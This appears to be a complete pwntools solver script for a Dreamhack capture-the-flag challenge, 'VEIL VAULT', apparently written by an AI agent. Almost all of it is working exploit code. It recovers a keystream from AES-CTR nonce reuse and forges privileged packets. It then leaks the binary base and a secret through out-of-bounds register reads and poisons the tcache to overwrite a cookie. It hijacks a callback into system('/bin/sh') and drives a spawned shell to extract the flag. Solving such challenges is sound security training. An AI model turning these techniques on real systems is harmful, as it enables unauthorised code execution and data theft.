#!/usr/bin/env python3
# VEIL VAULT  - full solver
#   local : python3 solve.py
#   remote: python3 solve.py host3.dreamhack.games 14055
import sys, re, time
from pwn import *

context.log_level = 'info'
CWD = "/tmp/claude-0/s/524547676719/scratchpad/veilvault"
BIN = CWD + "/chall"

if len(sys.argv) > 2:
    io = remote(sys.argv[1], int(sys.argv[2]))
else:
    io = process(BIN, cwd=CWD)

TMO = 15

# ---- banner / session id (printed as %016lx of the little-endian 8 bytes) ----
banner = io.recvuntil(b"> ", timeout=TMO)
V  = int(re.search(rb"session ([0-9a-f]{16})", banner).group(1), 16)
sb = [(V >> (8*i)) & 0xff for i in range(8)]            # session key bytes
log.info("session = %016x" % V)

# ---- AES-128-CTR with ZERO IV reused for every packet => fixed keystream.
#      'E hex' encrypts  "USER|"+hex  ; recover keystream from known prefix+data.
def E(data):
    io.sendline(b"E " + data.hex().encode())
    r  = io.recvuntil(b"> ", timeout=TMO)
    ct = bytes.fromhex(re.search(rb"C ([0-9a-f]+)", r).group(1).decode())
    pt = b"USER|" + data
    return bytes(ct[i] ^ pt[i] for i in range(len(pt)))
ks = E(b"A" * 24)                      # also clears GATE 01
log.info("keystream(%d) recovered" % len(ks))

# ---- forge a ROOT packet: decrypt(C)=="ROOT|"+instr  => C = ("ROOT|"+instr)^ks
def R(instr):
    pt = b"ROOT|" + bytes(instr)
    ct = bytes(pt[i] ^ ks[i] for i in range(len(pt)))
    io.sendline(b"R " + ct.hex().encode())
    return io.recvuntil(b"> ", timeout=TMO)

# VM opcode byte is "transformed": decoded = raw ^ session_byte[pos]; pos 0 here.
def op(d): return d ^ sb[0]
def leak(reg):
    r = R([op(0x22), reg & 0xff])
    return int(re.search(rb"leak\[-?\d+\]=([0-9a-f]+)", r).group(1), 16)
def alloc(slot, sz):
    r = R([op(0x31), slot, sz & 0xff, (sz >> 8) & 0xff])
    return int(re.search(rb"alloc\[\d+\]=0x([0-9a-f]+)", r).group(1), 16)
def show(slot): return R([op(0x33), slot])
def free(slot): return R([op(0x32), slot])
def edit(slot, imm): return R([op(0x34), slot] + list(imm.to_bytes(8, 'little')))

# ---- GATE 02: enable VM diagnostic mode (single 0x55 instruction) ----
R([op(0x55)])

# ---- GATES 03-07: leak register file (neg index reaches binary globals) ----
S     = leak(0xfb)          # reg[-5] = [0x7120]  random 8-byte secret
_     = leak(0xfc)          # reg[-4]
binsh = leak(0xfd)          # reg[-3] = [0x7130]  &"/bin/sh"  = base+0x7010
mainv = leak(0xfe)          # reg[-2] = [0x7138]  &main       = base+0x3f13
_     = leak(0xff)          # reg[-1]
base  = binsh - 0x7010
assert mainv == base + 0x3f13, "base leak sanity failed"
log.success("base = %#x   secret S = %#x" % (base, S))

# ---- GATES 08-19: heap dance that sets up a tcache dup over &cookie ----
alloc(0, 0x80); alloc(1, 0x80); show(0); show(1); free(0); show(0); alloc(0, 0x80)
A2 = alloc(2, 0x80)                 # [0x7210] = slot2 chunk
show(2); free(0); free(2); show(2)

# ---- GATE 20: edit UAF slot2 fd (safe-linked) so next alloc returns &cookie ----
#      check forces imm == (A2>>12) ^ (base+0x72a0)
edit(2, (A2 >> 12) ^ (base + 0x72a0))

alloc(2, 0x80)                      # pop A2
A3 = alloc(3, 0x80)                 # pop &cookie
assert A3 == base + 0x72a0, "tcache poison missed: %#x" % A3
log.success("slot3 chunk == &cookie (%#x)" % A3)

# ---- GATE 23: write cookie so callback target = S ^ cookie = base+0x266e(win) ----
#      check forces imm == S ^ (base+0x266e)
edit(3, S ^ (base + 0x266e))

# ---- GATE 24: opcode 0x44 -> calls win(0x266e) = system("/bin/sh") ----
io.sendline(b"R " + bytes((b"ROOT|" + bytes([op(0x44)]))[i] ^ ks[i] for i in range(6)).hex().encode())
time.sleep(0.5)
io.sendline(b"echo PWN_$((6*7))")
io.recvuntil(b"PWN_42", timeout=TMO)
log.success("shell obtained in parent (holds fd 198 to vault)")

# ---- POST-RCE: talk the vault protocol on fd 198.
#      dash forbids multi-digit fd redirs -> exec bash; dd = unbuffered bridge.
io.sendline(b"exec /bin/bash")
time.sleep(0.5)
io.clean(0.5)      # drop echo newline / any shell noise before the raw bridge
io.sendline(b"dd bs=64 <&198 2>/dev/null & dd bs=64 >&198 2>/dev/null")
time.sleep(0.6)

BLK = 64
def vrecv(): return io.recvn(BLK, timeout=TMO)
def vsend(b): io.send(b.ljust(BLK, b"\0")); time.sleep(0.2)

# Vault is AES-CTR with ITS OWN key but same ZERO-IV reuse; first msg is the
# known plaintext "STATUS|READY" -> recover the 64-byte vault keystream.
c0  = vrecv()
p0  = b"STATUS|READY".ljust(BLK, b"\0")
vks = bytes(c0[i] ^ p0[i] for i in range(BLK))
def venc(pt): pt = pt.ljust(BLK, b"\0"); return bytes(pt[i] ^ vks[i] for i in range(BLK))
def vdec(ct): return bytes(ct[i] ^ vks[i] for i in range(BLK))
assert vdec(c0).rstrip(b"\0") == b"STATUS|READY"
log.info("vault keystream recovered (STATUS|READY)")

# token-chained handshake: each reply carries T=<8 hex>, echo it in next request.
prefixes = [b"ROOT|ACK|STATUS", b"ROOT|MAP|", b"ROOT|IDENTITY|", b"ROOT|POLICY|",
            b"ROOT|CIPHER|", b"ROOT|NONCE|", b"ROOT|AUDIT|", b"ROOT|SHARD|", b"ROOT|LEASE|"]
token = b""
for i, pfx in enumerate(prefixes):
    vsend(venc(pfx if i == 0 else pfx + token))
    text = vdec(vrecv()).rstrip(b"\0")
    log.info("vault[%d] %s" % (i, text.decode(errors='replace')))
    m = re.search(rb"T=([0-9a-f]+)", text)
    token = m.group(1) if m else b""

vsend(venc(b"ROOT|FETCH|" + token))
final = vdec(vrecv()).rstrip(b"\0")
log.success("final: %s" % final.decode(errors='replace'))
mf = re.search(rb"(SH\{.*?\})", final)
if mf:
    log.success("FLAG = %s" % mf.group(1).decode())
else:
    log.warning("no SH{...} in final payload: %r" % final)
io.close()
